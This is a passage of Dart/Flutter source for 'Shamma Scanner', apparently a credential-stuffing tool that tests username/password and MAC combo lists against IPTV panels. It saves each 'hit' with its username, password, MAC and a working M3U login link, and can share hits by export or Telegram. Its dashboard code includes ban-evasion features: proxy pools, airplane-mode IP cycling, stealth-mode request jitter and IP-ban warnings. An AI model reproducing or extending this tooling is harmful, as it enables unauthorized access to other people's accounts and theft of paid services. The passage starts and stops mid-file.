      final providedM3u = hit['m3u']?.toString() ?? '';
      if (providedM3u.isNotEmpty) {
        m3uLink = providedM3u;
      } else if (userVal.isNotEmpty && passVal.isNotEmpty) {
        try {
          final pu = Uri.parse(portalBaseUrl.isNotEmpty ? portalBaseUrl : rawHost);
          final b2 = pu.hasPort ? '${pu.scheme}://${pu.host}:${pu.port}' : '${pu.scheme}://${pu.host}';
          m3uLink = '$b2/get.php?username=$userVal&password=$passVal&type=m3u_plus';
        } catch (_) {}
      }

      final liveCountries = _countriesLine(liveCats);

      String _ver = '?';
      try { final pi = await PackageInfo.fromPlatform(); _ver = pi.version; } catch (_) {}

      final b = StringBuffer();
      b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      b.writeln('🔱 MINI HIT #$hitNumber — Shamma Scanner v$_ver');
      b.writeln('⏱ $scanDate  ·  👤 ${widget.scannerName}');
      b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      if (panelNameVal.isNotEmpty) b.writeln('🛡 Provider      : $panelNameVal');
      if (portalBaseUrl.isNotEmpty) b.writeln('🌐 Portail       : $portalBaseUrl');
      if (countryVal.isNotEmpty)    b.writeln('🗺 Pays serveur  : $countryVal');
      if (portalVer.isNotEmpty)     b.writeln('🏷 Version       : $portalVer');
      if (latencyVal is int && latencyVal >= 0) b.writeln('⚡ Latence       : ${latencyVal} ms');
      b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      if (isMag && macVal.isNotEmpty) b.writeln('🔑 MAC          : $macVal');
      if (!isMag && userVal.isNotEmpty) {
        b.writeln('👤 User         : $userVal');
        if (passVal.isNotEmpty) b.writeln('🔒 Pass         : $passVal');
      }
      if (m3uLink.isNotEmpty) b.writeln('🔗 M3U          : $m3uLink');
      b.writeln('${expIcon(expVal)}⏳ Expiration   : $expVal');
      if (isTrialVal.isNotEmpty && isTrialVal != 'null')
        b.writeln('💳 Type         : ${isTrialVal.toLowerCase() == 'true' || isTrialVal == '1' ? 'TRIAL' : 'Payant'}');
      if (planNameVal.isNotEmpty) b.writeln('📦 Forfait      : $planNameVal');
      if (maxConn.isNotEmpty)     b.writeln('🔌 Max conn.    : $maxConn' +
          (activeConn.isNotEmpty ? '  ·  Actives : $activeConn' : ''));
      b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      b.writeln('📺 LIVE    : $liveTotal chaînes  ·  $liveBouquets bouquets');
      b.writeln('🎬 VOD     : $vodTotal films    ·  $vodBouquets catégories');
      b.writeln('📚 SÉRIES  : $seriesTotal séries   ·  $serBouquets catégories');
      if (liveCountries.isNotEmpty) b.writeln('🌍 Pays Live : $liveCountries');

      // Tests de flux (Player API, M3U, TS, Enigma2, MAC) — mêmes codes que full hit
      final hasTests = (streamTests != null && streamTests.isNotEmpty) || fluxStVal.isNotEmpty;
      if (hasTests) {
        b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
        b.writeln('📡 Flux testés');
        if (fluxStVal.isNotEmpty && fluxStVal != 'N/A') {
          b.writeln('   • Live stream : $fluxStVal');
        }
        if (streamTests != null) {
          if (streamTests['player_api'] != null) b.writeln('   • Player API  : ${streamTests['player_api']}');
          if (streamTests['m3u']        != null) b.writeln('   • M3U         : ${streamTests['m3u']}');
          if (streamTests['ts']         != null) b.writeln('   • TS          : ${streamTests['ts']}');
          if (streamTests['enigma2']    != null) b.writeln('   • Enigma2     : ${streamTests['enigma2']}');
          if (streamTests['mac']        != null) b.writeln('   • MAC stream  : ${streamTests['mac']}');
        }
      }

      b.writeln('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
      b.writeln();

      await file.writeAsString(b.toString(), mode: FileMode.append);
    } catch (e) {
      print("Erreur sauvegarde mini-hit: $e");
    }
  }

  @override
  Widget build(BuildContext context) {
    return PopScope(
      canPop: !_isScanning,
      onPopInvokedWithResult: (didPop, result) async {
        if (didPop) return;
        final shouldLeave = await _confirmExit();
        if (shouldLeave && mounted) SystemNavigator.pop();
      },
      child: Scaffold(
      backgroundColor: const Color(0xFF0A0A1A),
      appBar: AppBar(
        backgroundColor: const Color(0xFF0d0d1f),
        iconTheme: const IconThemeData(color: Colors.white70),
        title: Row(children: [
          const Icon(Icons.radar, color: Colors.cyanAccent, size: 20),
          const SizedBox(width: 8),
          const Text('Shamma Scanner',
              style: TextStyle(color: Colors.cyanAccent, fontWeight: FontWeight.bold, fontSize: 16)),
          const Spacer(),
          // v6.9.46 — Diagnostic scan : « Pourquoi ça fail ? »
          Tooltip(
            message: 'Diagnostic du scan',
            child: IconButton(
              icon: const Icon(Icons.analytics_outlined, color: Colors.cyanAccent, size: 20),
              onPressed: _showScanDiagnostic,
            ),
          ),
        ]),
        bottom: PreferredSize(
          preferredSize: const Size.fromHeight(24),
          child: Container(
            height: 24,
            decoration: BoxDecoration(
              color: Colors.black.withValues(alpha: 0.6),
              border: Border(top: BorderSide(color: Colors.white.withValues(alpha: 0.08))),
            ),
            padding: const EdgeInsets.symmetric(horizontal: 12),
            child: Row(children: [
              AnimatedBuilder(
                animation: _pulseAnim,
                builder: (_, __) => Container(
                  width: 7, height: 7,
                  decoration: BoxDecoration(
                    shape: BoxShape.circle,
                    color: (_isScanning ? Colors.greenAccent : Colors.redAccent).withValues(alpha: _isScanning ? _pulseAnim.value : 0.6),
                    boxShadow: _isScanning ? [BoxShadow(color: Colors.greenAccent.withValues(alpha: _pulseAnim.value * 0.6), blurRadius: 6, spreadRadius: 1)] : null,
                  ),
                ),
              ),
              const SizedBox(width: 6),
              Text(
                _isScanning ? t('dash_scan_running') : (_hits > 0 ? t('dash_scan_done') : t('dash_scan_stopped')),
                style: TextStyle(
                  color: _isScanning ? Colors.greenAccent : Colors.white38,
                  fontSize: 9,
                  fontWeight: FontWeight.bold,
                  letterSpacing: 1.2,
                ),
              ),
              const SizedBox(width: 10),
              Expanded(
                child: Builder(builder: (_) {
                  final activeBots = _botSlots.where((b) => b['status'] == 'SCAN').toList();
                  final combo = activeBots.isNotEmpty ? (activeBots.first['combo']?.toString() ?? '') : '';
                  return Text(
                    combo.isNotEmpty ? combo : (widget.server),
                    style: const TextStyle(color: Colors.white38, fontSize: 9, fontFamily: 'monospace'),
                    overflow: TextOverflow.ellipsis,
                  );
                }),
              ),
              if (_benchmarking) const Padding(
                padding: EdgeInsets.only(right: 8),
                child: Text('Benchmark UA…',
                  style: TextStyle(color: Colors.orangeAccent, fontSize: 9, fontWeight: FontWeight.bold)),
              ),
              if (!_benchmarking && _autoForcedUa != null) Padding(
                padding: const EdgeInsets.only(right: 8),
                child: Text('UA $_autoForcedUa',
                  style: const TextStyle(color: Colors.greenAccent, fontSize: 9, fontWeight: FontWeight.bold)),
              ),
              if (_autoPaused) const Padding(
                padding: EdgeInsets.only(right: 8),
                child: Text('AUTO-PAUSE',
                  style: TextStyle(color: Colors.orangeAccent, fontSize: 9, fontWeight: FontWeight.bold)),
              ),
              if (_isScanning) Text(
                '${(_tested / (widget.combos.isNotEmpty ? widget.combos.length : 1) * 100).round()}%',
                style: const TextStyle(color: Colors.cyanAccent, fontSize: 9, fontWeight: FontWeight.bold),
              ),
              if (_netStatus != null) ...[
                const SizedBox(width: 10),
                _buildNetBadge(_netStatus!),
              ],
            ]),
          ),
        ),
        actions: [
          IconButton(
            tooltip: '${t('db_accounts_lib')}${_libCount > 0 ? " ($_libCount)" : ""}',
            onPressed: _openLibrary,
            icon: Stack(clipBehavior: Clip.none, children: [
              const Icon(Icons.library_books, color: Colors.tealAccent),
              if (_libCount > 0) Positioned(
                right: -6, top: -4,
                child: Container(
                  padding: const EdgeInsets.symmetric(horizontal: 4, vertical: 1),
                  decoration: BoxDecoration(
                    color: Colors.tealAccent,
                    borderRadius: BorderRadius.circular(8),
                  ),
                  constraints: const BoxConstraints(minWidth: 14),
                  child: Text(
                    _libCount > 99 ? '99+' : '$_libCount',
                    style: const TextStyle(color: Colors.black, fontSize: 9, fontWeight: FontWeight.bold),
                    textAlign: TextAlign.center,
                  ),
                ),
              ),
            ]),
          ),
          if (_foundHits.isNotEmpty) ...[
            IconButton(
              icon: const Icon(Icons.playlist_add_check),
              color: Colors.purpleAccent,
              tooltip: t('dash_export_m3u'),
              onPressed: _exportM3u,
            ),
            IconButton(
              icon: const Icon(Icons.table_chart),
              color: Colors.amberAccent,
              tooltip: t('dash_export_csv'),
              onPressed: _exportCsv,
            ),
            IconButton(
              icon: const Icon(Icons.share),
              color: Colors.greenAccent,
              tooltip: t('dash_share_hits'),
              onPressed: _shareHitsFile,
            ),
          ],
          if (_liveLogs.isNotEmpty)
            IconButton(
              icon: const Icon(Icons.download_for_offline),
              color: Colors.white54,
              tooltip: t('dash_export_log'),
              onPressed: _exportFullLog,
            ),
          IconButton(
            icon: Icon(_airplaneModeEnabled ? Icons.airplanemode_active : Icons.airplanemode_inactive),
            color: _airplaneModeEnabled ? Colors.orangeAccent : Colors.white38,
            tooltip: _airplaneModeEnabled ? 'Anti-ban avion : ON' : 'Anti-ban avion : OFF',
            onPressed: () async {
              final prefs = await SharedPreferences.getInstance();
              setState(() => _airplaneModeEnabled = !_airplaneModeEnabled);
              await prefs.setBool('airplane_mode_enabled', _airplaneModeEnabled);
              if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(
                duration: const Duration(seconds: 2),
                backgroundColor: _airplaneModeEnabled ? Colors.orange[800] : Colors.grey[800],
                content: Text(_airplaneModeEnabled
                    ? '✈ Anti-ban avion activé — nécessite AirplaneModToggler'
                    : '✈ Anti-ban avion désactivé'),
              ));
            },
          ),
          IconButton(
            icon: Icon(_soundEnabled ? Icons.volume_up : Icons.volume_off),
            color: _soundEnabled ? Colors.green : Colors.grey,
            tooltip: t('sound_settings'),
            onPressed: _showSoundDialog,
          ),
          IconButton(
            icon: Icon(_telegramEnabled ? Icons.notifications_active : Icons.notifications_off),
            color: _telegramEnabled ? Colors.cyan : Colors.grey,
            tooltip: t('telegram_optional'),
            onPressed: _showTelegramDialog,
          ),
        ],
      ),
      body: Container(
        decoration: const BoxDecoration(
          gradient: LinearGradient(
            begin: Alignment.topCenter,
            end: Alignment.bottomCenter,
            colors: [Color(0xFF050A14), Color(0xFF0A0F1E)],
          ),
        ),
        child: LayoutBuilder(builder: (context, constraints) {
          final isNarrow = constraints.maxWidth < 400;
          final isWide = Platform.isWindows || constraints.maxWidth >= 600;
          final hPad = isNarrow ? 8.0 : 16.0;
          final banners = <Widget>[
            if (_showVpnBanner)
              Container(
                margin: const EdgeInsets.only(bottom: 6),
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
                decoration: BoxDecoration(
                  gradient: const LinearGradient(colors: [Color(0xFF7F1D1D), Color(0xFFB91C1C)]),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(color: Colors.redAccent),
                ),
                child: Row(children: [
                  const Icon(Icons.vpn_lock, color: Colors.yellowAccent, size: 18),
                  const SizedBox(width: 8),
                  Expanded(
                    child: Text(
                      // v6.9.41 — message précis selon le contexte : si on
                      // tape sans proxy (direct ou extrême), seul le VPN/4G
                      // peut aider ; avec proxys on suggère d'en charger
                      // d'autres. L'ancien message « change de pool de
                      // proxys » était trompeur quand les proxys n'étaient
                      // pas utilisés (mode extrême avant v6.9.41).
                      widget.useProxies
                          ? 'IP ou proxys grillés — charge une nouvelle pool ou change de VPN, sinon le scan ne donnera rien.'
                          : 'IP grillée — tu scannes sans proxy. Charge une pool de proxys ou change de VPN/4G pour continuer.',
                      style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 12),
                    ),
                  ),
                  IconButton(
                    icon: const Icon(Icons.close, color: Colors.white70, size: 18),
                    tooltip: t('g_hide'),
                    onPressed: () => setState(() => _showVpnBanner = false),
                  ),
                ]),
              ),
            if (widget.isExtreme)
              Container(
                margin: const EdgeInsets.only(bottom: 6),
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                decoration: BoxDecoration(
                  gradient: const LinearGradient(colors: [Color(0xFF8B0000), Color(0xFFCC0000)]),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(color: Colors.redAccent),
                ),
                child: Row(children: [
                  const Icon(Icons.bolt, color: Colors.yellowAccent, size: 16),
                  const SizedBox(width: 6),
                  Text(t('dash_extreme_active'), style: const TextStyle(color: Colors.yellowAccent, fontWeight: FontWeight.bold, fontSize: 12, letterSpacing: 1.2)),
                  const Spacer(),
                  Text('${widget.threads} threads • timeout 3s', style: const TextStyle(color: Colors.white70, fontSize: 10)),
                ]),
              ),
            if (ScannerService.stealthMode)
              Container(
                margin: const EdgeInsets.only(bottom: 6),
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                decoration: BoxDecoration(
                  color: Colors.green.withValues(alpha: 0.08),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(color: Colors.greenAccent.withValues(alpha: 0.5)),
                ),
                child: Row(children: [
                  const Icon(Icons.visibility_off, color: Colors.greenAccent, size: 14),
                  const SizedBox(width: 6),
                  const Text('🕵️ STEALTH MODE', style: TextStyle(color: Colors.greenAccent, fontWeight: FontWeight.bold, fontSize: 11, letterSpacing: 1.1)),
                  const Spacer(),
                  Text(
                    '${ScannerService.stealthDelayMinMs}–${ScannerService.stealthDelayMaxMs}ms jitter',
                    style: const TextStyle(color: Colors.white54, fontSize: 10),
                  ),
                ]),
              ),
            if (ScannerService.boostMode)
              Container(
                margin: const EdgeInsets.only(bottom: 6),
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                decoration: BoxDecoration(
                  color: Colors.orange.withValues(alpha: 0.1),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(color: Colors.orangeAccent.withValues(alpha: 0.6)),
                ),
                child: Row(children: [
                  const Icon(Icons.bolt, color: Colors.orangeAccent, size: 14),
                  const SizedBox(width: 6),
                  const Text('⚡ BOOST MODE', style: TextStyle(color: Colors.orangeAccent, fontWeight: FontWeight.bold, fontSize: 11, letterSpacing: 1.1)),
                  const Spacer(),
                  Text('${widget.threads} threads · 8s timeout',
                      style: const TextStyle(color: Colors.white54, fontSize: 10)),
                ]),
              ),
            if (ScannerService.smartScanEnabled)
              Container(
                margin: const EdgeInsets.only(bottom: 6),
                padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
                decoration: BoxDecoration(
                  color: Colors.blue.withValues(alpha: 0.08),
                  borderRadius: BorderRadius.circular(6),
                  border: Border.all(color: Colors.blueAccent.withValues(alpha: 0.5)),
                ),
                child: Row(children: [
                  const Icon(Icons.psychology, color: Colors.blueAccent, size: 14),
                  const SizedBox(width: 6),
                  const Text('🧠 SMART SCAN', style: TextStyle(color: Colors.blueAccent, fontWeight: FontWeight.bold, fontSize: 11, letterSpacing: 1.1)),
                  const Spacer(),
                  Text('${ScannerService.smartScanOptimalThreads} threads (calibrés)',
                      style: const TextStyle(color: Colors.white54, fontSize: 10)),
                ]),
              ),
            if (_isHoneypot)
              Container(
                padding: const EdgeInsets.all(8),
                color: Colors.red,
                child: Text(t('honeypot_banner'), style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold)),
              ),
          ];

          if (isWide) {
            return SizedBox.expand(
              child: Row(crossAxisAlignment: CrossAxisAlignment.start, children: [
                // ── Panneau gauche : monitoring du scan ──────────────────────
                Expanded(
                  flex: 55,
                  child: SingleChildScrollView(
                    padding: EdgeInsets.all(hPad),
                    child: Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
                      _buildHero(),  // v6.9.82
                      const SizedBox(height: 10),
                      ...banners,
                      const SizedBox(height: 8),
                      _buildStatsStrip(),
                      const SizedBox(height: 8),
                      _buildBotsPanel(),
                      if (widget.useProxies) const SizedBox(height: 8),
                      if (widget.useProxies) _buildProxiesPanel(),
                      const SizedBox(height: 10),
                      _buildControlButtons(),
                      const SizedBox(height: 10),
                      _buildCheckExpiry(),
                    ]),
                  ),
                ),
                Container(width: 1, color: Colors.white10),
                // ── Panneau droit : infos serveur + résultats ────────────────
                Expanded(
                  flex: 45,
                  child: Padding(
                    padding: EdgeInsets.all(hPad),
                    child: Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
                      // v6.9.68 — zone qui scrolle (infos serveur + MACS)
                      Expanded(
                        child: SingleChildScrollView(
                          child: Column(crossAxisAlignment: CrossAxisAlignment.stretch, children: [
                            _buildServerInfoCompact(),
                            if (widget.serverType == 'mag') ...[
                              const SizedBox(height: 8),
                              _buildMacsCombosPanel(),
                            ],
                          ]),
                        ),
                      ),
                      // v6.9.68 — carte Hits épinglée en bas, toujours visible
                      const SizedBox(height: 8),
                      _buildHitsEntry(),
                    ]),
                  ),
                ),
              ]),
            );
          }

          // ── Layout mobile (colonne unique) ───────────────────────────────
          return SingleChildScrollView(
            padding: EdgeInsets.symmetric(horizontal: hPad, vertical: 8),
            child: Column(
              mainAxisSize: MainAxisSize.min,
              crossAxisAlignment: CrossAxisAlignment.stretch,
              children: [
                _buildHero(),  // v6.9.82 — bandeau héros en haut
                const SizedBox(height: 10),
                ...banners,
                const SizedBox(height: 10),
                _buildServerInfoCompact(),
                if (widget.serverType == 'mag') ...[
                  const SizedBox(height: 10),
                  _buildMacsCombosPanel(),
                ],
                const SizedBox(height: 10),
                _buildStatsStrip(),
                const SizedBox(height: 8),
                _buildBotsPanel(),
                if (widget.useProxies) const SizedBox(height: 8),
                if (widget.useProxies) _buildProxiesPanel(),
                const SizedBox(height: 10),
                _buildControlButtons(),
                const SizedBox(height: 10),
                _buildCheckExpiry(),
                const SizedBox(height: 10),
                _buildHitsEntry(),
              ],
            ),
          );
        }),
      ),
      ),
    );
  }

  // v6.9.82 — En-tête héros : bandeau à dégradé en haut du dashboard, avec
  // nom du serveur en grand, horloge, et code de statut en vert/jaune/rouge
  // selon l'état du scan. Fait respirer l'écran et met l'accent couleur du
  // thème en évidence.
  Widget _buildHero() {
    final primary = ThemeProvider.instance.current.cockInfo;
    final result  = ThemeProvider.instance.current.cockResult;
    final warn    = ThemeProvider.instance.current.cockWarn;
    final now = DateTime.now();
    final hh = now.hour.toString().padLeft(2, '0');
    final mm = now.minute.toString().padLeft(2, '0');
    final badge = _isScanning
        ? (_isPaused ? ('⏸ ${t('dash_paused')}', warn) : ('▶ ${t('dash_scanning')}', result))
        : ('⏹ ${t('dash_stopped')}', const Color(0xFF9CA3AF));
    return Container(
      height: 72,
      padding: const EdgeInsets.fromLTRB(14, 10, 14, 10),
      decoration: BoxDecoration(
        borderRadius: BorderRadius.circular(12),
        gradient: LinearGradient(
          begin: Alignment.topLeft, end: Alignment.bottomRight,
          colors: [
            primary.withValues(alpha: 0.22),
            primary.withValues(alpha: 0.05),
            const Color(0xFF0C0C1A),
          ],
          stops: const [0.0, 0.6, 1.0],
        ),
        border: Border.all(color: primary.withValues(alpha: 0.35)),
        boxShadow: [BoxShadow(color: primary.withValues(alpha: 0.18), blurRadius: 14, spreadRadius: -4)],
      ),
      child: Row(children: [
        Container(
          width: 36, height: 36,
          decoration: BoxDecoration(
            color: primary.withValues(alpha: 0.18),
            borderRadius: BorderRadius.circular(10),
          ),
          child: Icon(Icons.radar, color: primary, size: 20),
        ),
        const SizedBox(width: 12),
        Expanded(child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            Text(_shortHostDashboard(widget.server),
                maxLines: 1, overflow: TextOverflow.ellipsis,
                style: const TextStyle(color: Colors.white, fontSize: 15, fontWeight: FontWeight.bold, letterSpacing: 0.3)),
            const SizedBox(height: 2),
            Row(children: [
              Container(
                padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 2),
                decoration: BoxDecoration(
                  color: badge.$2.withValues(alpha: 0.15),
                  borderRadius: BorderRadius.circular(3),
                ),
                child: Text(badge.$1, style: TextStyle(color: badge.$2, fontSize: 9, letterSpacing: 0.8, fontWeight: FontWeight.w600)),
              ),
              const SizedBox(width: 8),
              Text(widget.serverType.toUpperCase(),
                  style: const TextStyle(color: Colors.white38, fontSize: 9, letterSpacing: 1.2)),
            ]),
          ],
        )),
        Column(crossAxisAlignment: CrossAxisAlignment.end, mainAxisAlignment: MainAxisAlignment.center, children: [
          Text('$hh:$mm',
              style: const TextStyle(color: Colors.white, fontSize: 18, fontFamily: 'monospace', fontWeight: FontWeight.w500, height: 1.0)),
          const SizedBox(height: 2),
          Text('CPM $_cpm',
              style: TextStyle(color: primary, fontSize: 10, fontFamily: 'monospace', letterSpacing: 0.4)),
        ]),
      ]),
    );
  }

  String _shortHostDashboard(String url) {
    var s = url.trim();
    s = s.replaceFirst(RegExp(r'^https?://'), '');
    s = s.replaceFirst(RegExp(r'/.*$'), '');
    return s.isEmpty ? url : s;
  }

  // ── Stats strip ────────────────────────────────────────────────────────────
  /// v6.9.54 — Refonte COCKPIT PRO : HITS en hero (grand chiffre vert),
  /// progression propre avec ETA, 3 stats CPM/vitesse/durée en grille
  /// compacte. Palette réduite à 3 rôles (vert = résultats, cyan = infos,
  /// amber = highlights). Plus de 6 couleurs criardes qui se battent.
  Widget _buildStatsStrip() {
    const kBg = Color(0xFF0C0C1A);
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kResult = ThemeProvider.instance.current.cockResult;
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kWarn = ThemeProvider.instance.current.cockWarn;

    return Container(
      decoration: BoxDecoration(
        color: kBg,
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      padding: const EdgeInsets.fromLTRB(14, 16, 14, 12),
      child: Column(children: [
        // HERO : grand chiffre HITS, c'est ce qui compte
        Text(t('dash_hits_found'),
            style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.5, fontWeight: FontWeight.w500)),
        const SizedBox(height: 2),
        Text('$_hits',
            style: TextStyle(color: kResult, fontSize: 48, fontFamily: 'monospace',
                height: 1.0, fontWeight: FontWeight.w500)),
        const SizedBox(height: 2),
        Text(t('dash_tested_suffix')
                .replaceAll('%1\$s', '$_total')
                .replaceAll('%2\$s', _hitRate.toStringAsFixed(1)),
            style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 11)),
        const SizedBox(height: 14),

        // Progression + ETA
        Container(
          decoration: BoxDecoration(color: kBgInner, borderRadius: BorderRadius.circular(8)),
          padding: const EdgeInsets.fromLTRB(12, 9, 12, 9),
          child: Column(children: [
            Row(mainAxisAlignment: MainAxisAlignment.spaceBetween, children: [
              Text(t('dash_progression'),
                  style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.w500)),
              Text('$_percent%  ·  ${t('dash_eta')} $_etaStr',
                  style: TextStyle(color: kWarn, fontSize: 11, fontFamily: 'monospace')),
            ]),
            const SizedBox(height: 6),
            ClipRRect(
              borderRadius: BorderRadius.circular(2),
              child: LinearProgressIndicator(
                value: _progress.clamp(0.0, 1.0), minHeight: 4,
                backgroundColor: Colors.white.withValues(alpha: 0.05),
                color: kInfo,
              ),
            ),
          ]),
        ),
        const SizedBox(height: 8),

        // 3 stats compactes en grille
        Row(children: [
          Expanded(child: _buildCompactStat('$_cpm', 'CPM', kInfo, kBgInner)),
          const SizedBox(width: 6),
          Expanded(child: _buildCompactStat('${(_cpm / 60).toStringAsFixed(1)}/s', t('dash_speed'), kWarn, kBgInner)),
          const SizedBox(width: 6),
          Expanded(child: _buildCompactStat(_fmtDuration(_elapsed), t('dash_duration'), const Color(0xFFA0A0B0), kBgInner)),
        ]),

        // Sparkline optionnelle, discrète
        if (_cpmHistory.isNotEmpty) ...[
          const SizedBox(height: 10),
          SizedBox(
            height: 24,
            child: _CpmSparkline(history: _cpmHistory.length > 20
                ? _cpmHistory.sublist(_cpmHistory.length - 20)
                : List.from(_cpmHistory)),
          ),
        ],
      ]),
    );
  }

  Widget _buildCompactStat(String value, String label, Color color, Color bg) {
    return Container(
      padding: const EdgeInsets.symmetric(vertical: 10, horizontal: 6),
      decoration: BoxDecoration(color: bg, borderRadius: BorderRadius.circular(8)),
      child: Column(children: [
        Text(value, style: TextStyle(color: color, fontSize: 15, fontFamily: 'monospace', fontWeight: FontWeight.w500)),
        const SizedBox(height: 2),
        Text(label, style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 9, letterSpacing: 0.8)),
      ]),
    );
  }

  // ── Bots panel ─────────────────────────────────────────────────────────────
  /// v6.9.54 — Refonte COCKPIT PRO : les bots passent d'une grille de pastilles
  /// 56×34 à des barres horizontales fines sur une seule ligne, résultats
  /// (hits/fails/erreurs/expirés) en chips compacts, palette unifiée.
  Widget _buildBotsPanel() {
    const kBg = Color(0xFF0C0C1A);
    const kBgInner = Color(0xFF11111C);
    const kMuted = Color(0xFF6A6A7A);
    final kInfo = ThemeProvider.instance.current.cockInfo;
    final kResult = ThemeProvider.instance.current.cockResult;
    final kWarn = ThemeProvider.instance.current.cockWarn;
    final kBad = ThemeProvider.instance.current.cockBad;

    return Container(
      padding: const EdgeInsets.fromLTRB(12, 12, 12, 12),
      decoration: BoxDecoration(
        color: kBg,
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: Colors.white.withValues(alpha: 0.06)),
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        // En-tête : titre + compteur threads
        Row(children: [
          Text(t('dash_bots_active').replaceAll('%1\$s', '${widget.threads}'),
              style: TextStyle(color: kMuted, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.w500)),
          const Spacer(),
          Text('$_tested / $_total',
              style: const TextStyle(color: Color(0xFFA0A0B0), fontSize: 10, fontFamily: 'monospace')),
        ]),
        const SizedBox(height: 10),

        // Chips résultats : hits / fails / erreurs / expirés
        Row(children: [
          Expanded(child: _resultChip('$_hits', t('dash_hits_lbl'), kResult, kBgInner)),
          const SizedBox(width: 4),
          Expanded(child: _resultChip('$_invalid', t('dash_fails_lbl'), kBad, kBgInner)),
          const SizedBox(width: 4),
          Expanded(child: _resultChip('$_errors', t('dash_err_lbl'), kWarn, kBgInner)),
          const SizedBox(width: 4),
          Expanded(child: _resultChip('$_expired', t('dash_exp_lbl'), const Color(0xFFBFA060), kBgInner)),
        ]),
        const SizedBox(height: 12),

        // Grille de bots en barres fines (une ligne scrollable si beaucoup)
        _buildBotsBars(kInfo, kResult, kWarn, kBad, kBgInner),
      ]),
    );
  }

  /// v6.9.54 — Chip résultat compact : valeur en gras + label minuscule.
  Widget _resultChip(String value, String label, Color color, Color bg) {
    return Container(
      padding: const EdgeInsets.symmetric(vertical: 6),
      decoration: BoxDecoration(
        color: bg,
        borderRadius: BorderRadius.circular(6),
        border: Border(left: BorderSide(color: color, width: 2)),
      ),
      child: Column(mainAxisSize: MainAxisSize.min, children: [
        Text(value, style: TextStyle(color: color, fontSize: 13, fontWeight: FontWeight.w500, fontFamily: 'monospace')),
        Text(label, style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 9)),
      ]),
    );
  }

  /// v6.9.54 — Bots en barres horizontales fines, compact, scrollable.
  /// v6.9.65 — Plafonné : en mode extrême (jusqu'à 500 threads) afficher toutes
  /// les pastilles remplissait tout l'écran et masquait les sections du dessous.
  /// On n'affiche plus qu'un échantillon (kMaxBots) + une pastille « +N » qui
  /// résume les bots restants, pour garder le panneau compact quel que soit le
  /// nombre de threads.
  Widget _buildBotsBars(Color kInfo, Color kResult, Color kWarn, Color kBad, Color kBgInner) {
    if (_botSlots.isEmpty) return const SizedBox.shrink();
    const kMaxBots = 24; // ~3 rangées sur mobile, reste lisible
    final shown = _botSlots.length > kMaxBots ? _botSlots.sublist(0, kMaxBots) : _botSlots;
    final hidden = _botSlots.length - shown.length;

    final chips = <Widget>[
      for (final e in shown.asMap().entries) _botChip(e.key, e.value, kInfo, kResult, kWarn, kBad, kBgInner),
    ];
    if (hidden > 0) {
      chips.add(Container(
        width: 62, height: 30,
        alignment: Alignment.center,
        decoration: BoxDecoration(
          color: kBgInner,
          borderRadius: BorderRadius.circular(6),
          border: Border(left: BorderSide(color: const Color(0xFF6A6A7A), width: 2.5)),
        ),
        child: Text('+$hidden',
            style: const TextStyle(color: Color(0xFF6A6A7A), fontSize: 11, fontWeight: FontWeight.w600, fontFamily: 'monospace')),
      ));
    }
    return Wrap(spacing: 4, runSpacing: 4, children: chips);
  }

  /// Une pastille bot individuelle (extrait de _buildBotsBars pour le plafond).
  Widget _botChip(int i, Map bot, Color kInfo, Color kResult, Color kWarn, Color kBad, Color kBgInner) {
    final status = bot['status'] as String;
    final code = (bot['code'] ?? '') as String;
    final started = bot['started'] as DateTime;
    final ms = DateTime.now().difference(started).inMilliseconds;
    final botElapsed = ms < 1000 ? '${ms}ms' : '${(ms / 1000).toStringAsFixed(1)}s';

    Color col; String label;
    if (status == 'HIT') { col = kResult; label = '✓'; }
    else if (status == 'SCAN') {
      final secs = ms / 1000.0;
      final limit = _macTimeout.inSeconds.toDouble();
      if (secs >= limit * 0.75) col = kWarn;
      else if (secs >= limit * 0.5) col = kWarn;
      else col = kInfo;
      label = botElapsed;
    }
    else if (code == 'T/O') { col = kWarn; label = 'T/O'; }
    else if (code == 'FAIL' || code == 'BAN_IP' || code == 'BAN_MAC' || code == 'BAN') { col = kBad; label = '✗'; }
    else if (code == 'EXPIRED') { col = const Color(0xFFBFA060); label = '⌛'; }
    else if (status == 'DONE') { col = const Color(0xFF6A6A7A); label = botElapsed; }
    else { col = Colors.white12; label = '—'; }

    return Tooltip(
      message: '${bot['combo'] ?? ''} ${code.isNotEmpty ? "[$code]" : ""}',
      preferBelow: true,
      child: Container(
        width: 62, height: 30,
        decoration: BoxDecoration(
